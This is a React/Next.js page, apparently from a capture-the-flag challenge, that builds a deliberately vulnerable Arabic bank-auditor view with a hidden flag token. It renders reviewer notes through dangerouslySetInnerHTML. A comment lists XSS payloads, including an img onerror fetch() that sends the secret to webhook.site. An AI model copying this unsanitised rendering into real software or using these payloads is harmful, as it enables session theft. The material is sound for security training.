"use client";

import { useEffect, useState } from "react";
import { useParams } from "next/navigation";
import Link from "next/link";
import {
  Building2,
  Shield,
  Eye,
  User,
  CreditCard,
  FileText,
  Clock,
  CheckCircle,
  XCircle,
  AlertTriangle,
  Loader2,
} from "lucide-react";

/**
 * BANK OPERATIONS - AUDITOR VIEW
 * 
 * This page is accessed by bank auditors to review loan applications.
 * It contains a hidden session secret that represents the FLAG.
 * 
 * The XSS payload stored in reviewerNotes will execute here and
 * can exfiltrate the auditor-session-secret value.
 */

interface Application {
  id: string;
  applicantName: string;
  nationalId: string;
  loanAmount: number;
  loanPurpose: string;
  monthlyIncome: number;
  employmentStatus: string;
  phoneNumber: string;
  email: string;
  status: "pending" | "under_review" | "approved" | "rejected";
  createdAt: string;
  reviewerNotes?: string;
}

// THE FLAG - Auditor Session Secret
const AUDITOR_SESSION_SECRET = "FLAG{1NZ4K_B4NK_XSS_M4ST3R_2024_AR4B1C_RTL}";

const statusConfig = {
  pending: {
    label: "قيد الانتظار",
    color: "bg-yellow-100 text-yellow-800 border-yellow-300",
    icon: Clock,
  },
  under_review: {
    label: "قيد المراجعة",
    color: "bg-blue-100 text-blue-800 border-blue-300",
    icon: FileText,
  },
  approved: {
    label: "تمت الموافقة",
    color: "bg-green-100 text-green-800 border-green-300",
    icon: CheckCircle,
  },
  rejected: {
    label: "مرفوض",
    color: "bg-red-100 text-red-800 border-red-300",
    icon: XCircle,
  },
};

export default function AuditorViewPage() {
  const params = useParams();
  const id = params.id as string;

  const [application, setApplication] = useState<Application | null>(null);
  const [loading, setLoading] = useState(true);
  const [error, setError] = useState<string | null>(null);

  useEffect(() => {
    async function fetchApplication() {
      try {
        const response = await fetch(`/api/applications/${id}`);
        const data = await response.json();

        if (!response.ok) {
          throw new Error(data.error || "فشل في تحميل الطلب");
        }

        setApplication(data.application);
      } catch (err) {
        setError(err instanceof Error ? err.message : "حدث خطأ غير متوقع");
      } finally {
        setLoading(false);
      }
    }

    fetchApplication();
  }, [id]);

  if (loading) {
    return (
      <div className="min-h-screen bg-gradient-to-br from-slate-900 via-slate-800 to-slate-900 flex items-center justify-center">
        <Loader2 className="w-12 h-12 text-bank-gold animate-spin" />
      </div>
    );
  }

  if (error || !application) {
    return (
      <div className="min-h-screen bg-gradient-to-br from-slate-900 via-slate-800 to-slate-900">
        <header className="bg-slate-950 text-white shadow-lg border-b border-bank-gold/30">
          <div className="container mx-auto px-4 py-4">
            <div className="flex items-center gap-4">
              <div className="w-12 h-12 bg-bank-gold rounded-lg flex items-center justify-center">
                <Shield className="w-8 h-8 text-slate-900" />
              </div>
              <div>
                <h1 className="text-2xl font-bold font-display">بوابة التدقيق المصرفي</h1>
                <p className="text-sm text-bank-gold">بنك إنزاك - قسم التدقيق</p>
              </div>
            </div>
          </div>
        </header>

        <main className="container mx-auto px-4 py-16">
          <div className="max-w-md mx-auto bg-slate-800 rounded-2xl shadow-xl p-8 text-center border border-bank-gold/30">
            <AlertTriangle className="w-16 h-16 text-red-400 mx-auto mb-4" />
            <h2 className="text-xl font-bold text-white mb-2">
              {error || "الطلب غير موجود"}
            </h2>
            <Link href="/" className="mt-4 inline-block px-6 py-3 bg-bank-gold text-slate-900 rounded-lg font-bold">
              العودة للرئيسية
            </Link>
          </div>
        </main>
      </div>
    );
  }

  const StatusIcon = statusConfig[application.status].icon;

  return (
    <div className="min-h-screen bg-gradient-to-br from-slate-900 via-slate-800 to-slate-900">
      {/* SECRET TOKEN - THE FLAG (hidden input that XSS should steal) */}
      <input
        type="hidden"
        id="auditor-session-secret"
        name="auditor-session-secret"
        value={AUDITOR_SESSION_SECRET}
        data-purpose="bank-auditor-authentication-token"
      />

      {/* Header */}
      <header className="bg-slate-950 text-white shadow-lg border-b border-bank-gold/30">
        <div className="container mx-auto px-4 py-4">
          <div className="flex items-center justify-between">
            <div className="flex items-center gap-4">
              <div className="w-12 h-12 bg-bank-gold rounded-lg flex items-center justify-center">
                <Shield className="w-8 h-8 text-slate-900" />
              </div>
              <div>
                <h1 className="text-2xl font-bold font-display">بوابة التدقيق المصرفي</h1>
                <p className="text-sm text-bank-gold">بنك إنزاك - قسم التدقيق</p>
              </div>
            </div>
            <div className="flex items-center gap-4">
              <div className="flex items-center gap-2 text-bank-gold">
                <Eye className="w-5 h-5" />
                <span className="text-sm">عرض القراءة فقط</span>
              </div>
              <Link href="/" className="px-4 py-2 bg-bank-gold/20 text-bank-gold rounded-lg hover:bg-bank-gold/30 transition-colors">
                الخروج
              </Link>
            </div>
          </div>
        </div>
      </header>

      {/* Security Warning Banner */}
      <div className="bg-amber-900/30 border-b border-amber-500/30">
        <div className="container mx-auto px-4 py-3">
          <div className="flex items-center gap-3 text-amber-300">
            <AlertTriangle className="w-5 h-5 flex-shrink-0" />
            <p className="text-sm">
              ⚠️ تحذير أمني: هذه الصفحة للمدققين المصرح لهم فقط. جميع الإجراءات مسجلة ومراقبة.
            </p>
          </div>
        </div>
      </div>

      {/* Main Content */}
      <main className="container mx-auto px-4 py-8">
        <div className="max-w-5xl mx-auto">
          {/* Application Header */}
          <div className="bg-slate-800/80 backdrop-blur rounded-2xl shadow-xl p-6 border border-slate-700 mb-6">
            <div className="flex flex-col md:flex-row justify-between items-start md:items-center gap-4">
              <div>
                <div className="flex items-center gap-3 mb-2">
                  <Building2 className="w-6 h-6 text-bank-gold" />
                  <h2 className="text-2xl font-bold text-white font-display">تقرير تدقيق القرض</h2>
                </div>
                <p className="text-slate-400">
                  رقم الطلب: <span className="font-mono text-bank-gold font-bold">{application.id}</span>
                </p>
              </div>
              <div className={`flex items-center gap-2 px-4 py-2 rounded-full border ${statusConfig[application.status].color}`}>
                <StatusIcon className="w-5 h-5" />
                <span className="font-medium">{statusConfig[application.status].label}</span>
              </div>
            </div>
          </div>

          {/* Details Grid */}
          <div className="grid md:grid-cols-2 gap-6 mb-6">
            {/* Applicant Info */}
            <div className="bg-slate-800/60 backdrop-blur rounded-xl p-6 border border-slate-700">
              <div className="flex items-center gap-3 mb-4">
                <User className="w-6 h-6 text-bank-gold" />
                <h3 className="text-lg font-bold text-white">بيانات المتقدم</h3>
              </div>
              <dl className="space-y-3">
                <div>
                  <dt className="text-xs text-slate-500 uppercase tracking-wider">الاسم الكامل</dt>
                  <dd className="text-white font-medium mt-1">{application.applicantName}</dd>
                </div>
                <div>
                  <dt className="text-xs text-slate-500 uppercase tracking-wider">رقم الهوية</dt>
                  <dd className="text-white font-mono mt-1">{application.nationalId}</dd>
                </div>
                <div>
                  <dt className="text-xs text-slate-500 uppercase tracking-wider">الحالة الوظيفية</dt>
                  <dd className="text-white mt-1">{application.employmentStatus}</dd>
                </div>
                <div>
                  <dt className="text-xs text-slate-500 uppercase tracking-wider">الدخل الشهري</dt>
                  <dd className="text-bank-gold font-bold mt-1">{application.monthlyIncome.toLocaleString("ar-SA")} ريال</dd>
                </div>
              </dl>
            </div>

            {/* Loan Details */}
            <div className="bg-slate-800/60 backdrop-blur rounded-xl p-6 border border-slate-700">
              <div className="flex items-center gap-3 mb-4">
                <CreditCard className="w-6 h-6 text-bank-gold" />
                <h3 className="text-lg font-bold text-white">تفاصيل القرض</h3>
              </div>
              <dl className="space-y-3">
                <div>
                  <dt className="text-xs text-slate-500 uppercase tracking-wider">المبلغ المطلوب</dt>
                  <dd className="text-3xl font-bold text-bank-gold mt-1">{application.loanAmount.toLocaleString("ar-SA")} ريال</dd>
                </div>
                <div>
                  <dt className="text-xs text-slate-500 uppercase tracking-wider">الغرض من القرض</dt>
                  <dd className="text-white mt-1">{application.loanPurpose}</dd>
                </div>
                <div>
                  <dt className="text-xs text-slate-500 uppercase tracking-wider">تاريخ التقديم</dt>
                  <dd className="text-white mt-1">
                    {new Date(application.createdAt).toLocaleDateString("ar-SA", {
                      year: "numeric",
                      month: "long",
                      day: "numeric",
                      hour: "2-digit",
                      minute: "2-digit",
                    })}
                  </dd>
                </div>
                <div>
                  <dt className="text-xs text-slate-500 uppercase tracking-wider">نسبة الدين للدخل</dt>
                  <dd className="text-white mt-1">
                    {((application.loanAmount / 12 / application.monthlyIncome) * 100).toFixed(1)}%
                  </dd>
                </div>
              </dl>
            </div>
          </div>

          {/* Contact Information */}
          <div className="bg-slate-800/60 backdrop-blur rounded-xl p-6 border border-slate-700 mb-6">
            <div className="flex items-center gap-3 mb-4">
              <FileText className="w-6 h-6 text-bank-gold" />
              <h3 className="text-lg font-bold text-white">معلومات الاتصال</h3>
            </div>
            <div className="grid md:grid-cols-2 gap-4">
              <div>
                <dt className="text-xs text-slate-500 uppercase tracking-wider">رقم الجوال</dt>
                <dd className="text-white font-mono mt-1">{application.phoneNumber}</dd>
              </div>
              <div>
                <dt className="text-xs text-slate-500 uppercase tracking-wider">البريد الإلكتروني</dt>
                <dd className="text-white mt-1">{application.email}</dd>
              </div>
            </div>
          </div>

          {/* INTERNAL REVIEWER NOTES - XSS VULNERABLE SECTION */}
          {application.reviewerNotes && (
            <div className="bg-gradient-to-br from-slate-800/80 to-slate-900/80 backdrop-blur rounded-2xl p-6 border-2 border-bank-gold/40">
              <div className="flex items-center gap-3 mb-4">
                <Shield className="w-6 h-6 text-bank-gold" />
                <h3 className="text-lg font-bold text-white">ملاحظات المراجعة الداخلية</h3>
                <span className="px-2 py-1 bg-amber-500/20 text-amber-400 text-xs rounded-full">سري</span>
              </div>
              
              {/* 
                VULNERABILITY: XSS Injection Point
                The reviewerNotes are rendered using dangerouslySetInnerHTML
                after flawed sanitization that can be bypassed.
                
                Working payloads:
                - <img src=x onerror="fetch('https://webhook.site/xxx?flag='+document.getElementById('auditor-session-secret').value)">
                - <svg onload="...">
                - <body onload="...">
                - <input onfocus="..." autofocus>
              */}
              <div
                className="bg-slate-900/50 rounded-lg p-4 text-slate-300 prose prose-invert prose-sm max-w-none"
                dangerouslySetInnerHTML={{
                  __html: application.reviewerNotes,
                }}
              />
            </div>
          )}

          {/* Audit Trail Footer */}
          <div className="mt-8 p-4 bg-slate-900/50 rounded-lg border border-slate-700">
            <div className="flex items-center justify-between text-sm text-slate-500">
              <span>آخر تحديث: {new Date().toLocaleString("ar-SA")}</span>
              <span>معرف الجلسة: AUD-{Math.random().toString(36).substr(2, 9).toUpperCase()}</span>
            </div>
          </div>
        </div>
      </main>

      {/* Footer */}
      <footer className="bg-slate-950 text-slate-400 py-6 mt-auto border-t border-slate-800">
        <div className="container mx-auto px-4">
          <div className="flex items-center justify-between">
            <div className="flex items-center gap-2">
              <Shield className="w-5 h-5 text-bank-gold" />
              <span className="text-sm">نظام التدقيق المصرفي - بنك إنزاك © 2024</span>
            </div>
            <div className="text-xs">الوصول مقيد للمستخدمين المصرح لهم فقط</div>
          </div>
        </div>
      </footer>
    </div>
  );
}
